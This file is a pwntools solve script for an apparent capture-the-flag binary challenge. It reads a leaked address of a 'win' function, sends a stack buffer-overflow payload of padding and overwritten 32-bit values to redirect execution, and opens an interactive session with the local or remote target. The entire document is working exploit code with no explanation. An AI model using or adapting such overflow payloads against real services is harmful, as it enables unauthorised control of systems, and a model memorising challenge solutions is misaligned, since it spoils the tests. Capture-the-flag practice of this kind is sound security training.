from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    chall.recvuntil(b'can be found here: ')
    win = int(chall.recvline()[:-2], 16)
    log.info(f'win: {hex(win)}')
    sla(b'What is your name?', b'what?\r')
    payload = b'\x00' * (0x20 + 0x6)
    payload += p(win + 0x2e03 + 0x800, 32) + p(win, 32)
    sla(b'your name?', payload)
    check()

if __name__ == "__main__":
    main()
